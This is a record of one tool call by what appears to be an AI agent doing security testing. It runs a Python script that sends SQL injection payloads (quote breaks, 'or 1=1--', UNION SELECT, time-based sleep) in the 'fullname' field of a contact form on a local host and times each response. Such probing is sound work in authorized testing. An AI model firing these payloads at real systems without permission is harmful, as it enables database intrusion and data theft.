# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport urllib.request, urllib.parse, time\nurl='http://127.0.0.1:32867/send.php'\npayloads=[\"test'\", 'test\"', \"test'--\", \"test' and 1=1--\", \"test' or 1=1--\", \"test' UNION SELECT 1--\", \"test' or sleep(3)--\", 'test\" or 1=1--', \"test' AND (SELECT 1)=1--\"]\nfor p in payloads:\n    data=urllib.parse.urlencode({'email':'a@b.com','fullname':p,'phone':'123','subject':'t'}).encode()\n    t=time.time()\n    try:\n        r=urllib.request.urlopen(url, data=data, timeout=10)\n        body=r.read().decode(errors='replace')\n        print('%.2fs | %r | %s | sent=%s' % (time.time()-t, p, r.status, 'Contact sent successfully' in body))\n    except Exception as e:\n        print('%.2fs | %r | ERR %s' % (time.time()-t, p, e))\nPY"},"identifier":"python_sqli_tests_fixed"}
```

